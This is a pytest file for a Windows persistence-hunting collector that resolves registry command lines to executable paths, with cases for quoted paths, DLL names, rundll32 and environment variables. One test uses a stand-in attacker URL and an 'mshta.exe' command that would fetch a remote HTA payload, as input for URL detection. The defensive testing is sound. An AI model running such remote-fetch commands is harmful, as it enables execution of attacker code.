"""Command-line to executable resolution.

These cases were all real false-positive sources during development: registry
entries that store a bare DLL name, interpreters that launch a payload, and URLs
that must never be treated as paths.
"""

from __future__ import annotations

import os
from pathlib import Path

import pytest
from hth.collectors.persistence.commandline import (
    command_uses_url,
    resolve_executable,
    split_command,
)


def test_quoted_path_with_arguments():
    command = r'"C:\Program Files\App\app.exe" --background'
    assert resolve_executable(command) == r"C:\Program Files\App\app.exe"


def test_unquoted_path():
    path = str(Path(os.environ["SystemRoot"]) / "System32" / "notepad.exe")
    assert resolve_executable(f"{path} /a") == path


def test_bare_system_binary_is_resolved():
    resolved = resolve_executable("notepad.exe")
    assert resolved is not None
    assert resolved.endswith("notepad.exe")


def test_bare_dll_name_resolves_inside_system32():
    """netsh helper values store 'authfwcfg.dll' with no directory."""
    resolved = resolve_executable("authfwcfg.dll")
    if resolved is None:
        pytest.skip("authfwcfg.dll not present on this build")
    assert Path(resolved).is_file()
    assert Path(resolved).parent.name.lower() == "system32"


def test_missing_binary_is_none_not_a_relative_path():
    assert resolve_executable("definitely-not-a-real-binary-xyz.exe") is None


def test_url_is_never_a_path():
    assert resolve_executable("https://evil.example/payload.exe") is None
    assert command_uses_url("mshta.exe https://evil.example/a.hta") == "https://evil.example/a.hta"


def test_rundll32_payload_is_followed():
    payload = str(Path(os.environ["SystemRoot"]) / "System32" / "shell32.dll")
    command = f'rundll32.exe "{payload}",Control_RunDLL'
    assert resolve_executable(command) == payload


def test_environment_variable_is_expanded():
    command = r"%SystemRoot%\System32\notepad.exe"
    resolved = resolve_executable(command)
    assert resolved is not None
    assert resolved.endswith("notepad.exe")


def test_systemroot_prefix_is_expanded():
    assert resolve_executable(r"\SystemRoot\System32\notepad.exe") is not None


def test_split_command_keeps_quoted_groups():
    assert split_command(r'"a b" c d') == ["a b", "c", "d"]


def test_empty_command_is_none():
    assert resolve_executable("") is None
    assert resolve_executable("   ") is None
